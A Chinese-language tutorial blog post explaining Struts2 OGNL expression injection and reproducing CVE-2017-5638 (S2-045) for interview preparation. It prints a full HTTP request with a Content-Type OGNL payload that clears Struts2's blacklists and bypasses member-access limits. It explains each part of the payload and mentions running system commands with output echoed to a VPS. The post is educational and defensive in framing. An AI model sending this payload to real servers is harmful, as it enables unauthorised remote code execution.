#  【补基础】Java Struts2实现RCE  
原创 师傅爱喝水
                        师傅爱喝水  师傅爱喝水   2026-12-01 01:00  
  
> 面试常问Java 框架漏洞。今天一次讲透 Struts2 漏洞的原理。  
  
## 一、Struts2 是什么？  
  
**Struts2 是一套 Java Web 框架。**  
  
以前写代码，手搓 100 行，真正干活的业务逻辑可能只有十几行，剩下的全是语法规范、重复的模板代码——**Struts2 解决的就是这个问题**  
。  
- 诞生于 **2001 年**  
  
- 如今仍有维护，但已不是主流，遇见了几乎都是  
老**站点**  
  
![](https://mmbiz.qpic.cn/sz_mmbiz_png/x602SQboUbhX29pqtmEtfvJlvWQdauvThle9IicDZEibfooTKRUFCkugicibwficLTRzVQcKZarEJhgSBcmZFIEuLmeiaJbzZPKh2yJ84icAAKQepw/640?wx_fmt=png&from=appmsg "")  
  
**最直观的识别特征：**  
  
![](https://mmbiz.qpic.cn/mmbiz_png/x602SQboUbjqDGeluiao018lCibcOUeUgP35qCDIUpI4gxJVZibhUUv9xe0G5PNFqKv1ube09LVj6TYjiaKYHzOdibalicuberajiaCibOERJOpiawRs/640?wx_fmt=png&from=appmsg "")  
  
![](https://mmbiz.qpic.cn/mmbiz_png/x602SQboUbiancHmNL7S22TOzj8wZkQhqydHYscdyMgJiayHEcz0VuEUhxJAlSLGfSfyGlpJZe8sp1lic0LPs0FR2yhRUsH40yUJyRTI2BEqpU/640?wx_fmt=png&from=appmsg "")  
> 请求路径以 .action  
 或 .do  
 结尾的页面，非常好辨别。  
  
## 二、漏洞的根源：OGNL 表达式  
  
当年为了方便开发，Struts2 引入了 **OGNL（Object-Graph Navigation Language）表达式**  
，并且**允许它调用 Java 对象和方法**  
。  
  
本意是方便开发者自己使用，但问题来了：  
> **一旦开发者不注意，让用户的请求数据也进入了 OGNL 表达式，用户就可控了。**  
  
  
这就是 **OGNL 表达式注入**  
的起点。  
  
![](https://mmbiz.qpic.cn/mmbiz_png/x602SQboUbiakAthm8fKGfbm5G094TDbtib1n1nazs2iaRAwY3W49Phs5LCAVnOIKxaCQ4yHfewsXpCVxZVTW8waLaMPSe74N24ELQCmpplCkg/640?wx_fmt=png&from=appmsg "")  
## 三、利用思路  
  
漏洞出现后，官方和攻击者展开了长期博弈，大体分两条线：  
1. **限制用户的可控注入面**  
——减少用户能触达 OGNL 的入口  
  
1. **限制 OGNL 能调用的危险函数**  
——黑名单、沙箱机制  
  
后来 Struts2 还引入了**沙箱 + 黑名单**  
概念，被限制的方法都不能直接使用。  
  
**但问题在于：**  
 注入面没有控制住，用户依然可以**先删除黑名单限制的方法，再进行注入**  
——实现对Java方法的调用。  
## 四、实战复现  
  
<table><thead><tr><th style="color: rgb(0, 0, 0);font-size: 16px;line-height: 1.5em;letter-spacing: 0em;text-align: left;font-weight: bold;background: none left top / auto no-repeat scroll padding-box border-box rgb(240, 240, 240);height: auto;border-style: solid;border-width: 1px;border-color: rgba(204, 204, 204, 0.4);border-radius: 0px;padding: 5px 10px;min-width: 85px;"><section><span leaf="">项目</span></section></th><th data-colwidth="317" style="color: rgb(0, 0, 0);font-size: 16px;line-height: 1.5em;letter-spacing: 0em;text-align: left;font-weight: bold;background: none left top / auto no-repeat scroll padding-box border-box rgb(240, 240, 240);height: auto;border-style: solid;border-width: 1px;border-color: rgba(204, 204, 204, 0.4);border-radius: 0px;padding: 5px 10px;min-width: 85px;"><section><span leaf="">内容</span></section></th></tr></thead><tbody><tr style="color: rgb(0, 0, 0);background-attachment: scroll;background-clip: border-box;background-color: rgb(255, 255, 255);background-image: none;background-origin: padding-box;background-position-x: left;background-position-y: top;background-repeat: no-repeat;background-size: auto;width: auto;height: auto;"><td style="padding-top: 5px;padding-right: 10px;padding-bottom: 5px;padding-left: 10px;min-width: 85px;border-top-style: solid;border-bottom-style: solid;border-left-style: solid;border-right-style: solid;border-top-width: 1px;border-bottom-width: 1px;border-left-width: 1px;border-right-width: 1px;border-top-color: rgba(204, 204, 204, 0.4);border-bottom-color: rgba(204, 204, 204, 0.4);border-left-color: rgba(204, 204, 204, 0.4);border-right-color: rgba(204, 204, 204, 0.4);border-top-left-radius: 0px;border-top-right-radius: 0px;border-bottom-right-radius: 0px;border-bottom-left-radius: 0px;"><strong style="color: rgb(0, 0, 0);font-weight: bold;background-attachment: scroll;background-clip: border-box;background-color: rgba(0, 0, 0, 0);background-image: none;background-origin: padding-box;background-position-x: left;background-position-y: top;background-repeat: no-repeat;background-size: auto;width: auto;height: auto;margin-top: 0px;margin-bottom: 0px;margin-left: 0px;margin-right: 0px;padding-top: 0px;padding-bottom: 0px;padding-left: 0px;padding-right: 0px;border-top-style: none;border-bottom-style: none;border-left-style: none;border-right-style: none;border-top-width: 3px;border-bottom-width: 3px;border-left-width: 3px;border-right-width: 3px;border-top-color: rgba(0, 0, 0, 0.4);border-bottom-color: rgba(0, 0, 0, 0.4);border-left-color: rgba(0, 0, 0, 0.4);border-right-color: rgba(0, 0, 0, 0.4);border-top-left-radius: 0px;border-top-right-radius: 0px;border-bottom-right-radius: 0px;border-bottom-left-radius: 0px;"><span leaf="">漏洞名称</span></strong></td><td data-colwidth="317" style="padding-top: 5px;padding-right: 10px;padding-bottom: 5px;padding-left: 10px;min-width: 85px;border-top-style: solid;border-bottom-style: solid;border-left-style: solid;border-right-style: solid;border-top-width: 1px;border-bottom-width: 1px;border-left-width: 1px;border-right-width: 1px;border-top-color: rgba(204, 204, 204, 0.4);border-bottom-color: rgba(204, 204, 204, 0.4);border-left-color: rgba(204, 204, 204, 0.4);border-right-color: rgba(204, 204, 204, 0.4);border-top-left-radius: 0px;border-top-right-radius: 0px;border-bottom-right-radius: 0px;border-bottom-left-radius: 0px;"><section><span leaf="">Apache Struts2 Jakarta Multipart 解析器 Content-Type OGNL 注入</span></section></td></tr><tr style="color: rgb(0, 0, 0);background-attachment: scroll;background-clip: border-box;background-color: rgb(248, 248, 248);background-image: none;background-origin: padding-box;background-position-x: left;background-position-y: top;background-repeat: no-repeat;background-size: auto;width: auto;height: auto;"><td style="padding-top: 5px;padding-right: 10px;padding-bottom: 5px;padding-left: 10px;min-width: 85px;border-top-style: solid;border-bottom-style: solid;border-left-style: solid;border-right-style: solid;border-top-width: 1px;border-bottom-width: 1px;border-left-width: 1px;border-right-width: 1px;border-top-color: rgba(204, 204, 204, 0.4);border-bottom-color: rgba(204, 204, 204, 0.4);border-left-color: rgba(204, 204, 204, 0.4);border-right-color: rgba(204, 204, 204, 0.4);border-top-left-radius: 0px;border-top-right-radius: 0px;border-bottom-right-radius: 0px;border-bottom-left-radius: 0px;"><strong style="color: rgb(0, 0, 0);font-weight: bold;background-attachment: scroll;background-clip: border-box;background-color: rgba(0, 0, 0, 0);background-image: none;background-origin: padding-box;background-position-x: left;background-position-y: top;background-repeat: no-repeat;background-size: auto;width: auto;height: auto;margin-top: 0px;margin-bottom: 0px;margin-left: 0px;margin-right: 0px;padding-top: 0px;padding-bottom: 0px;padding-left: 0px;padding-right: 0px;border-top-style: none;border-bottom-style: none;border-left-style: none;border-right-style: none;border-top-width: 3px;border-bottom-width: 3px;border-left-width: 3px;border-right-width: 3px;border-top-color: rgba(0, 0, 0, 0.4);border-bottom-color: rgba(0, 0, 0, 0.4);border-left-color: rgba(0, 0, 0, 0.4);border-right-color: rgba(0, 0, 0, 0.4);border-top-left-radius: 0px;border-top-right-radius: 0px;border-bottom-right-radius: 0px;border-bottom-left-radius: 0px;"><span leaf="">CVE 编号</span></strong></td><td data-colwidth="317" style="padding-top: 5px;padding-right: 10px;padding-bottom: 5px;padding-left: 10px;min-width: 85px;border-top-style: solid;border-bottom-style: solid;border-left-style: solid;border-right-style: solid;border-top-width: 1px;border-bottom-width: 1px;border-left-width: 1px;border-right-width: 1px;border-top-color: rgba(204, 204, 204, 0.4);border-bottom-color: rgba(204, 204, 204, 0.4);border-left-color: rgba(204, 204, 204, 0.4);border-right-color: rgba(204, 204, 204, 0.4);border-top-left-radius: 0px;border-top-right-radius: 0px;border-bottom-right-radius: 0px;border-bottom-left-radius: 0px;"><section><span leaf=""><span textstyle="" style="font-weight: bold;">CVE-2017-5638</span></span></section></td></tr><tr style="color: rgb(0, 0, 0);background-attachment: scroll;background-clip: border-box;background-color: rgb(248, 248, 248);background-image: none;background-origin: padding-box;background-position-x: left;background-position-y: top;background-repeat: no-repeat;background-size: auto;width: auto;height: auto;"><td style="padding-top: 5px;padding-right: 10px;padding-bottom: 5px;padding-left: 10px;min-width: 85px;border-top-style: solid;border-bottom-style: solid;border-left-style: solid;border-right-style: solid;border-top-width: 1px;border-bottom-width: 1px;border-left-width: 1px;border-right-width: 1px;border-top-color: rgba(204, 204, 204, 0.4);border-bottom-color: rgba(204, 204, 204, 0.4);border-left-color: rgba(204, 204, 204, 0.4);border-right-color: rgba(204, 204, 204, 0.4);border-top-left-radius: 0px;border-top-right-radius: 0px;border-bottom-right-radius: 0px;border-bottom-left-radius: 0px;"><strong style="color: rgb(0, 0, 0);font-weight: bold;background-attachment: scroll;background-clip: border-box;background-color: rgba(0, 0, 0, 0);background-image: none;background-origin: padding-box;background-position-x: left;background-position-y: top;background-repeat: no-repeat;background-size: auto;width: auto;height: auto;margin-top: 0px;margin-bottom: 0px;margin-left: 0px;margin-right: 0px;padding-top: 0px;padding-bottom: 0px;padding-left: 0px;padding-right: 0px;border-top-style: none;border-bottom-style: none;border-left-style: none;border-right-style: none;border-top-width: 3px;border-bottom-width: 3px;border-left-width: 3px;border-right-width: 3px;border-top-color: rgba(0, 0, 0, 0.4);border-bottom-color: rgba(0, 0, 0, 0.4);border-left-color: rgba(0, 0, 0, 0.4);border-right-color: rgba(0, 0, 0, 0.4);border-top-left-radius: 0px;border-top-right-radius: 0px;border-bottom-right-radius: 0px;border-bottom-left-radius: 0px;"><span leaf="">Source 点</span></strong></td><td data-colwidth="317" style="padding-top: 5px;padding-right: 10px;padding-bottom: 5px;padding-left: 10px;min-width: 85px;border-top-style: solid;border-bottom-style: solid;border-left-style: solid;border-right-style: solid;border-top-width: 1px;border-bottom-width: 1px;border-left-width: 1px;border-right-width: 1px;border-top-color: rgba(204, 204, 204, 0.4);border-bottom-color: rgba(204, 204, 204, 0.4);border-left-color: rgba(204, 204, 204, 0.4);border-right-color: rgba(204, 204, 204, 0.4);border-top-left-radius: 0px;border-top-right-radius: 0px;border-bottom-right-radius: 0px;border-bottom-left-radius: 0px;"><section><span leaf="">HTTP 请求头 </span><code><span leaf="">Content-Type</span></code><span leaf="">（</span><code><span leaf="">POST /</span></code><span leaf="">）</span></section></td></tr><tr style="color: rgb(0, 0, 0);background-attachment: scroll;background-clip: border-box;background-color: rgb(255, 255, 255);background-image: none;background-origin: padding-box;background-position-x: left;background-position-y: top;background-repeat: no-repeat;background-size: auto;width: auto;height: auto;"><td style="padding-top: 5px;padding-right: 10px;padding-bottom: 5px;padding-left: 10px;min-width: 85px;border-top-style: solid;border-bottom-style: solid;border-left-style: solid;border-right-style: solid;border-top-width: 1px;border-bottom-width: 1px;border-left-width: 1px;border-right-width: 1px;border-top-color: rgba(204, 204, 204, 0.4);border-bottom-color: rgba(204, 204, 204, 0.4);border-left-color: rgba(204, 204, 204, 0.4);border-right-color: rgba(204, 204, 204, 0.4);border-top-left-radius: 0px;border-top-right-radius: 0px;border-bottom-right-radius: 0px;border-bottom-left-radius: 0px;"><strong style="color: rgb(0, 0, 0);font-weight: bold;background-attachment: scroll;background-clip: border-box;background-color: rgba(0, 0, 0, 0);background-image: none;background-origin: padding-box;background-position-x: left;background-position-y: top;background-repeat: no-repeat;background-size: auto;width: auto;height: auto;margin-top: 0px;margin-bottom: 0px;margin-left: 0px;margin-right: 0px;padding-top: 0px;padding-bottom: 0px;padding-left: 0px;padding-right: 0px;border-top-style: none;border-bottom-style: none;border-left-style: none;border-right-style: none;border-top-width: 3px;border-bottom-width: 3px;border-left-width: 3px;border-right-width: 3px;border-top-color: rgba(0, 0, 0, 0.4);border-bottom-color: rgba(0, 0, 0, 0.4);border-left-color: rgba(0, 0, 0, 0.4);border-right-color: rgba(0, 0, 0, 0.4);border-top-left-radius: 0px;border-top-right-radius: 0px;border-bottom-right-radius: 0px;border-bottom-left-radius: 0px;"><span leaf="">漏洞类型</span></strong></td><td data-colwidth="317" style="padding-top: 5px;padding-right: 10px;padding-bottom: 5px;padding-left: 10px;min-width: 85px;border-top-style: solid;border-bottom-style: solid;border-left-style: solid;border-right-style: solid;border-top-width: 1px;border-bottom-width: 1px;border-left-width: 1px;border-right-width: 1px;border-top-color: rgba(204, 204, 204, 0.4);border-bottom-color: rgba(204, 204, 204, 0.4);border-left-color: rgba(204, 204, 204, 0.4);border-right-color: rgba(204, 204, 204, 0.4);border-top-left-radius: 0px;border-top-right-radius: 0px;border-bottom-right-radius: 0px;border-bottom-left-radius: 0px;"><section><span leaf="">OGNL 表达式注入 → </span><strong style="color: rgb(0, 0, 0);font-weight: bold;background-attachment: scroll;background-clip: border-box;background-color: rgba(0, 0, 0, 0);background-image: none;background-origin: padding-box;background-position-x: left;background-position-y: top;background-repeat: no-repeat;background-size: auto;width: auto;height: auto;margin-top: 0px;margin-bottom: 0px;margin-left: 0px;margin-right: 0px;padding-top: 0px;padding-bottom: 0px;padding-left: 0px;padding-right: 0px;border-top-style: none;border-bottom-style: none;border-left-style: none;border-right-style: none;border-top-width: 3px;border-bottom-width: 3px;border-left-width: 3px;border-right-width: 3px;border-top-color: rgba(0, 0, 0, 0.4);border-bottom-color: rgba(0, 0, 0, 0.4);border-left-color: rgba(0, 0, 0, 0.4);border-right-color: rgba(0, 0, 0, 0.4);border-top-left-radius: 0px;border-top-right-radius: 0px;border-bottom-right-radius: 0px;border-bottom-left-radius: 0px;"><span leaf="">RCE</span></strong></section></td></tr></tbody></table>  
  
**原理简述：**  
 Jakarta Multipart 解析器在处理请求时，会把 Content-Type  
 头的内容带入 OGNL 表达式解析。攻击者构造恶意 Content-Type  
，即可注入并执行 OGNL 表达式。  
  
相关请求包  
```
POST/HTTP/1.1
Host: xxx.xxx.xxx.xxx
User-Agent: Mozilla/5.0 (Windows NT 10.0; Win64; x64) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/120.0 Safari/537.36
Content-Type: %{(#n=~['multipart/form-data']).(#dm=@ognl.OgnlContext@DEFAULT_MEMBER_ACCESS).(#_memberAccess?(#_memberAccess=#dm):((#container=#context['com.opensymphony.xwork2.ActionContext.container']).(#ognlUtil=#container.getInstance(@com.opensymphony.xwork2.ognl.OgnlUtil@class)).(#ognlUtil.getExcludedPackageNames().clear()).(#ognlUtil.getExcludedClasses().clear()).(#context.setMemberAccess(#dm)))).(#resp=@org.apache.struts2.ServletActionContext@getResponse()).(#resp.addHeader('X-Struts-Poc','s2-045'))}
Content-Length: 0
Connection: close
```  
ONGL表达式语法如下：  
  
#变量名是OGNL 里定义的临时变量；  
  
@类名@静态方法是OGNL 调用 Java 静态成员的语法  
  
于是  
- #dm=@ognl.OgnlContext@DEFAULT_MEMBER_ACCESS  
作用是拿到默认访问权限对象，用来绕过 OGNL 的成员访问限制  
  
  
- #ognlUtil.getExcludedPackageNames().clear()  
#ognlUtil.getExcludedClasses().clear()  
  
作用是清空 Struts2 内置黑名单：移除被禁止调用的包、类，不然很多 Java 类不能调用  
  
  
- #context.setMemberAccess(#dm)  
作用是把高权限写回上下文，解除访问限制  
  
  
- #resp=@org.apache.struts2.ServletActionContext@getResponse()  
作用是拿到服务端 Response 对象  
  
  
组合到一起，实现对java方法的执行调用。  
  
**复现效果：**  
- 执行 hostname  
，在中转 VPS 上能看到回显主机名。  
  
![](https://mmbiz.qpic.cn/mmbiz_png/x602SQboUbiaSgu9WfiaNnYcLawuTDdxvao9j6J3VtENewLv6xBRtGJHgGokP25UvtFuOM2JmpuJRUVBNiaaVvouJgVibFwABdVldrGTS5WNgOI/640?wx_fmt=png&from=appmsg "")  
  
- 执行 ifconfig  
，能看到网卡信息![](https://mmbiz.qpic.cn/mmbiz_png/x602SQboUbiadr0fgdibUaNboL6DmcxwDUwWugEpt7cBt1Wta0xxOoicVpNapQXJAsfNnfcnibbKkWQHiau84XryicvABz7Ryga0gPiad7icZY9g7kg/640?wx_fmt=png&from=appmsg "")  
  
  
![](https://mmbiz.qpic.cn/sz_mmbiz_png/x602SQboUbhZ5Bsch7IezgkD4bibMGq3ak5SOOqYPWibMgCjAs1q9um0z0WZhxaLyZjLEveGN4yqV2ib8djYeQY2SQVAIFeT2ytM5kFDOt2VgY/640?wx_fmt=png&from=appmsg "")  
  
- **直接实现 RCE 效果**  
  
> 提示：执行 OGNL 表达式需要一个**公网 VPS 来回显结果**  
。  
  
## 五、现状  
  
黑盒下能成功执行ONGL表达式的案例**越来越少了**  
，原因如下：  
- **触发前置条件严苛**  
：需要特定组件版本、特定配置项、特定代码写法与请求路径  
  
比如：站点没有文件上传接口、已经换用其它上传解析器  
  
- **目标站点已修复**  
或**部署了 WAF比如：WAF 拦截恶意 Content-Type、框架版本已升级修复。**  
  
- **内置参数拦截策略**  
：黑盒测试无法满足触发条件  
  
比如：默认是 false，很少主动开启该配置；Action 都写死 namespace，不使用通配匹配。  
  
![](https://mmbiz.qpic.cn/sz_mmbiz_png/x602SQboUbhBMCYiaua9Xgicngvde33e5WGia0hibvFTvQ0ODNZEUmibliawswaHV0BKhTByKOShgbibOFEAIacvA1ccCVwbcfaoXEfXuJcQYQv3WY/640?wx_fmt=png&from=appmsg "")  
  
## 总结  
> **Struts2 漏洞的本质：用户可控数据进入 OGNL 表达式 → 表达式可调用 Java 方法 → RCE。**  
> 官方的修复思路是  
限制注入面 + 限制危险函数，但只要注入面没堵死，黑名单就能被绕过。这也是 Struts2 漏洞频发的根本原因。  
  
  
  
免责声明  
  
文中涉及的漏洞原理、复现思路及技术细节，  
严禁用于任何未经授权的测试、攻击或非法用途。任何未经目标系统所有者明确授权而进行的渗透测试、漏洞利用行为，均可能违反《中华人民共和国网络安全法》等相关法律法规，由此产生的一切后果由行为人  
自行承担。  
  
  
